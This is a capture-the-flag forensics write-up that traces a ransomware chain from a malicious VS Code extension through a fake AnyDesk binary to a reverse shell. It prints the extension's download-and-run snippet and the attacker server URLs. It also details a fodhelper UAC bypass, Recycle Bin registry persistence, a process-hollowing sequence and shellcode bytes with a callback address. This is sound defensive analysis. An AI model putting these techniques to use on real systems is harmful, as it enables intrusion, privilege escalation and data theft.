# Intern

**Category:** Forensics · **Points:** 331 · **Solves at capture:** 14 · **Flag:** `COMPFEST18{hopefully_there_isnt_too_much_questions_qTgfNy54o8T1jucd}`

## Challenge Description

> A company's employee fell victim to a ransomware attack. Your intern did a terrible acquisition job and missed many artifacts. There are two evidence sets: `{12b27ea2-...}` from the captured criminal's computer and `{f1733278-...}` from the victim's. The investigation is a 30-question forensic questionnaire; the final flag is the reward.

The title is doing double duty here. The "intern" who collected the evidence left you with an intentionally incomplete acquisition — no single forensic tool answers everything. You have to piece together a seven-stage attack chain across two machines by chasing artifacts that a sloppy evidence collection left behind.

> **Safety note:** The challenge author confirms that the samples are real, working malware. Do not run them. All analysis below was done statically with `strings`, hash utilities, disassemblers, and purpose-built parsing scripts, or dynamically inside an isolated sandbox environment.

## Initial Analysis

The evidence set contains three large forensic images:

| Image | Represents |
|---|---|
| `{12b27ea2-0101-4435-a4af-5a8743ce345f}` | The captured criminal's computer |
| `{f1733278-c744-4bf0-9b9a-b1dfb278f4bf}` | The victim's computer |

A third artifact exists for integrity-check purposes. The very first question asks for the BLAKE3 hashes of all three images — a standard chain-of-custody step to confirm the evidence was not tampered with or corrupted in transit.

```bash
b3sum artifact1 artifact2 artifact3
# 6d97129e85a6552bb07a8a83037eae7cda2022ffd4370b7dbc8a2ed59c05f696
# deff31d22f07b9f546b146d1417e758bf77e260d39b18ec8eb5d29d9dc58cb9b
# 233138454a22accfea9eaaf76bda028d8787acbf16aed83fd6291eff05d3b748
```

Because the acquisition was deliberately poor, no one tool answered every question. The toolbox across the full investigation included:

- AD1 extraction and general filesystem searching
- Chromium browser SQLite databases (`History`, `Login Data`, `Local State`)
- Discord and Telegram LevelDB/cache/session-storage data
- Git tag and diff history on a cloned repository
- Go symbol recovery and static disassembly
- `strings`, `file`, `sha256sum`, `blake3`
- A small elliptic-curve decryption script (Python)
- A process-memory capture script for extracting live shellcode

A useful first pass when facing large evidence images is to build a file list and grep it aggressively before mounting anything:

```bash
find extracted/ -type f > files.txt
grep -Eai 'discord|telegram|vscode|history|cookies|login data|local state' files.txt
```

## The Investigation / Core Findings

### Stage 1 — Entry point: the malicious VS Code extension

The victim installed a VS Code extension called **`vscode-helloworld`** from a GitHub release page. The Chromium `History` database on the victim's machine recorded the download timestamp. Chromium stores timestamps as microseconds since 1 January 1601 (not the Unix epoch), so the conversion in SQL looks like:

```sql
SELECT
    datetime(v.visit_time/1000000-11644473600, 'unixepoch') AS utc_time,
    u.url,
    u.title
FROM visits v
JOIN urls u ON u.id = v.url
ORDER BY v.visit_time;
```

The download happened at **2026-06-27 11:02:24 UTC** from:

```
https://github.com/whiskerstein-cf/helloworld-vscode/releases/tag/0.3.0
```

The original public repository had been taken down, but the challenge supplied a local clone. Diffing the Git tags revealed that version **`0.2.0`** was when the extension turned malicious. The injected JavaScript was easy to spot:

```javascript
const SAVE_DIR = 'C:\\Users\\Public\\Music';
const FILE_NAME = 'AnyDesk.exe';
const URL = 'http://192.168.0.114:6767/AnyDesk.exe';

const child = spawn(targetPath, [], {
    detached: true,
    stdio: 'ignore'
});
```

Installing the extension caused it to silently download a file into `C:\Users\Public\Music` and run it in the background. The file was named `AnyDesk.exe` to look like a legitimate remote-desktop tool.

---

### Stage 2 — The fake AnyDesk ransomware

The downloaded binary (SHA-256: `28b8c8225d52edd5b654a9b89a875b556ebfb06c8b818ca132e2fef06a98a189`) is a Go binary, not the real AnyDesk. Recovered Go symbols exposed its real purpose:

```
main.buildCurve
main.(*CustomCurve).Encrypt
main.(*CustomCurve).MessageToPoint
main.encryptFile
main.processFolderInPlace
main.zipFiles
main.sendZipToServer
```

It encrypted victim documents using a **custom elliptic-curve ElGamal scheme**, zipped the results, and exfiltrated the archive to `http://192.168.0.114:5000/submit`.

The encryption scheme used a random scalar `k` to compute:

```
C1 = k·G
C2 = M + k·Q
```

The catastrophic implementation flaw: `k` was drawn from the range 1–4. That means we can brute-force `k` for every ciphertext block by checking which value satisfies `k·G == C1`, then recover the plaintext as `M = C2 − k·Q`:

```python
for off in range(0, len(ciphertext), 130):
    c1 = decode_point(ciphertext[off:off+65])
    c2 = decode_point(ciphertext[off+65:off+130])

    k = next(k for k in range(1, 5) if scalar_mul(k, G) == c1)
    shared = scalar_mul(k, Q)
    message_point = point_add(c2, (shared[0], -shared[1] % p))

    block = message_point[0].to_bytes(32, "big")
    plaintext += block.split(b"\xff", 1)[0]
```

The recovered `notes.txt` began with a UTF-16 LE BOM and contained:

```
Company website: http://10.0.2.15:7070
```

---

### Stage 3 — Reconstructing the criminal group

The criminal's machine held Discord and Telegram artifacts. Even when the application databases are incomplete, Electron and Chromium apps scatter data across cache entries, LevelDB logs, session storage, local storage, downloaded images, and JavaScript bundles. String-grepping the recovered data revealed:

- Communication happened over **Discord** and **Telegram**
- The hacker had **two partners** (three people total)
- The Discord participants were **`whiskerstein`** and **`dooggdogg`**
- The third partner went by **`goose`**
- The group built **four malicious binaries** in total

Browser-saved credentials from the criminal's Chromium profile also exposed the exfiltration panel login:

```
hehewhiskerstein:.v4SQ4Ls&9dUi-wz
```

Recovering saved passwords from a Chromium profile requires the `Local State` file (for the app-bound encryption key), the `Login Data` SQLite database, and — on Windows — the correct DPAPI context. Copying only `Login Data` is usually not enough on modern Chromium builds, which is exactly why an "intern" acquisition fails here.

---

### Stage 4 — Three more binaries: the second malware chain

The ransomware's Go code also downloaded three additional executables from the criminal's server:

```
http://192.168.0.114:9000/WindowsDefender.exe
http://192.168.0.114:9000/wsl.exe
http://192.168.0.114:9000/code.exe
```

Again, every filename was chosen to look routine. Their SHA-256 hashes:

```
1e33cf8fbb72a4ec463e6b7a680d0d8ff5a2f1859cdb518b4abd052cb3f3338a  WindowsDefender.exe
c6a1b3235de1ea5ae084826098fad4d5f781b21ec3d6f959db186dde9b3cd87d  wsl.exe
481ae0e266362df553befed223c1b85087da423416d5215fb8484fbc49a33dd9   code.exe
```

---

### Stage 5 — `code.exe`: UAC bypass via fodhelper

**`code.exe`** (named to look like VS Code's own binary) was the first link in the privilege-escalation chain. Strings and API imports pointed directly at the technique:

```
Software\Classes\ms-settings\CurVer
DelegateExecute
fodhelper.exe
C:\Users\Public\Music\wsl.exe
```

This is the classic **`fodhelper.exe` UAC bypass** (MITRE ATT&CK T1548.002). UAC is the Windows prompt that asks "do you want to allow this app to make changes?" The bypass works by writing a fake shell handler into the per-user `ms-settings` registry key and then launching `fodhelper.exe`, a trusted Windows binary that auto-elevates. Because `fodhelper` consults the handler to find what to run, the attacker's command — `wsl.exe` — executes at high integrity with no consent prompt shown to the user.

---

### Stage 6 — `wsl.exe`: Recycle Bin persistence

**`wsl.exe`** (named to look like the Windows Subsystem for Linux launcher) handled persistence. Its Go imports included the Windows registry package, and the key registry path was a giveaway:

```
SOFTWARE\Classes\CLSID\{645FF040-5081-101B-9F08-00AA002F954E}\shell
```

That CLSID is the Windows **Recycle Bin**. The malware created an `open\command` subkey and set the default value to `WindowsDefender.exe`. The full persistence path:

```
HKLM\SOFTWARE\Classes\CLSID\
    {645FF040-5081-101B-9F08-00AA002F954E}\
    shell\open\command
```

This is user-triggered persistence: every time the victim opens the Recycle Bin, Windows Explorer consults the shell handler and launches the attacker's binary. It's subtle because the Recycle Bin is a very ordinary thing to click.

---

### Stage 7 — `WindowsDefender.exe`: process hollowing into Explorer

The final executable — **`WindowsDefender.exe`** — performed **process hollowing**, a technique where a legitimate process is created in a suspended state and then its code is replaced with attacker-controlled shellcode before it resumes.

The API call sequence was unmistakable:

```
CreateProcessA("C:\\Windows\\explorer.exe", ...)   ← spawn explorer, suspended
ZwQueryInformationProcess(...)                      ← locate the PEB
ReadProcessMemory(...)                              ← find the image base
ReadProcessMemory(...)                              ← parse the PE header
WriteProcessMemory(...)                             ← overwrite the entry point
ResumeThread(...)                                   ← go
```

The operating system and casual observers see `explorer.exe` running. The code at its entry point is now the attacker's shellcode.

The `WriteProcessMemory` trace gave us exactly what we needed to extract the payload:

```
KERNEL32.WriteProcessMemory(
    handle=000000c0,
    dest=1400100b0,
    src=c000094000,    ← shellcode buffer in the malware's address space
    size=00000200,     ← 512 bytes
    ...
)
```

Reading 512 bytes from offset `0xc000094000` in the malware's process memory (via `/proc/<pid>/mem` in an isolated Linux environment) produced a standard x64 Metasploit-style position-independent shellcode:

```
fc 48 83 e4 f0 e8 cc 00 00 00 41 51 41 50 52 48
31 d2 65 48 8b 52 60 48 8b 52 18 48 8b 52 20 56
...
```

BLAKE3 hash of the 512-byte shellcode:

```
c609f009cb0336f68b67b5c5c768d6da4542c342c20e1fa28f4a828b3308d83d
```

At offset `0xf4` in the shellcode was an immediate value encoding a `sockaddr_in` structure — the reverse shell's callback address:

```
49 bc 02 00 2a ee c0 a8 64 42
         ^^^^^ ^^^^^^^^^^^
         port  IPv4 address (network byte order)
```

Decoding it:

```python
port = int.from_bytes(bytes.fromhex("2aee"), "big")   # 10990
ip   = ".".join(str(x) for x in bytes.fromhex("c0a86442"))  # 192.168.100.66
```

The reverse shell called back to **`192.168.100.66:10990`**.

---

## Key Artifacts & Answers

| Q | Finding | Answer |
|--:|---|---|
| 1 | BLAKE3 hashes of all three evidence images | `6d97129e...`, `deff31d2...`, `233138...` |
| 2 | Malicious VS Code extension name | `vscode-helloworld` |
| 3 | GitHub release URL the victim visited | `https://github.com/whiskerstein-cf/helloworld-vscode/releases/tag/0.3.0` |
| 4 | Download timestamp (UTC) | `2026-06-27 11:02:24` |
| 5 | Number of releases on the repository | `3` |
| 6 | First malicious version | `0.2.0` |
| 7 | URL the extension downloaded the dropper from | `http://192.168.0.114:6767/AnyDesk.exe` |
| 8 | SHA-256 of the fake AnyDesk binary | `28b8c822...` |
| 9 | Decrypted content of `notes.txt` | `Company website: http://10.0.2.15:7070` |
| 10 | Communication platforms used by the group | `Discord,Telegram` |
| 11 | Number of partners | `2` |
| 12 | Discord usernames | `whiskerstein,dooggdogg` |
| 13 | Third partner alias | `goose` |
| 14 | Total malicious binaries created | `4` |
| 15 | Exfiltration endpoint | `http://192.168.0.114:5000/submit` |
| 16 | Web panel credentials | `hehewhiskerstein:.v4SQ4Ls&9dUi-wz` |
| 17 | URLs of the three second-stage payloads | `…/WindowsDefender.exe`, `…/wsl.exe`, `…/code.exe` |
| 18 | SHA-256 hashes of all three payloads | `1e33cf8f...`, `c6a1b323...`, `481ae0e2...` |
| 19 | Binary that performed the UAC bypass | `code.exe` |
| 20 | Privilege escalation technique | `UAC bypass` |
| 21 | MITRE ATT&CK technique ID | `T1548.002` |
| 22 | Trusted Windows binary abused | `fodhelper.exe` |
| 23 | Command launched after UAC bypass | `C:\Users\Public\Music\wsl.exe` |
| 24 | Binary that established persistence | `wsl.exe` |
| 25 | Windows object whose registry handler was hijacked | `Recycle Bin` |
| 26 | Binary triggered by the persistence mechanism | `WindowsDefender.exe` |
| 27 | Code injection technique | `Process Hollowing` |
| 28 | Host process hollowed | `C:\Windows\explorer.exe` |
| 29 | BLAKE3 hash of the extracted shellcode | `c609f009cb0336f68b67b5c5c768d6da4542c342c20e1fa28f4a828b3308d83d` |
| 30 | Reverse shell callback address | `192.168.100.66:10990` |

## Flag

```
COMPFEST18{hopefully_there_isnt_too_much_questions_qTgfNy54o8T1jucd}
```

## Key Takeaways

**The attack chain at a glance:**

```
vscode-helloworld (extension)
  └─► AnyDesk.exe (fake — Go ransomware, custom EC-ElGamal, k ∈ {1,2,3,4})
        └─► code.exe      [UAC bypass via fodhelper.exe → T1548.002]
              └─► wsl.exe  [Recycle Bin CLSID registry persistence]
                    └─► WindowsDefender.exe  [process hollowing into explorer.exe]
                          └─► reverse shell → 192.168.100.66:10990
```

**Lessons for defenders and future challenges:**

- **Filename camouflage is a first-class tactic.** Every binary in this chain used a trusted name (AnyDesk, WSL, Windows Defender, VS Code, Explorer). Never trust a name — always trust the hash and behavior.
- **Broken crypto is still crypto-looking.** The custom EC-ElGamal scheme looked sophisticated. The fatal flaw — `k ∈ {1,2,3,4}` — only appeared after reading the disassembly carefully. When you see custom crypto in a CTF, always look for the key-generation step.
- **Incomplete acquisitions are realistic.** Real incident response frequently works from partial evidence. The challenge trained the skill of cross-referencing browser databases, app caches, and registry artifacts when a full disk image is not available.
- **DPAPI context matters.** Recovering Chromium-saved passwords requires `Local State` alongside `Login Data`. This is a common gotcha in DFIR competitions and real investigations alike.
- **The `sockaddr_in` structure is a reliable shellcode landmark.** Once you locate a reverse-shell payload, the callback address is almost always encoded as a raw `sockaddr_in` at a fixed offset. Two bytes of port (network byte order) followed by four bytes of IP is a pattern worth memorizing.
- **Recycle Bin CLSID persistence (`{645FF040-5081-101B-9F08-00AA002F954E}`) is a real-world technique** documented in multiple red-team frameworks. It is low-profile because most users and analysts do not think of the Recycle Bin as a persistence location.
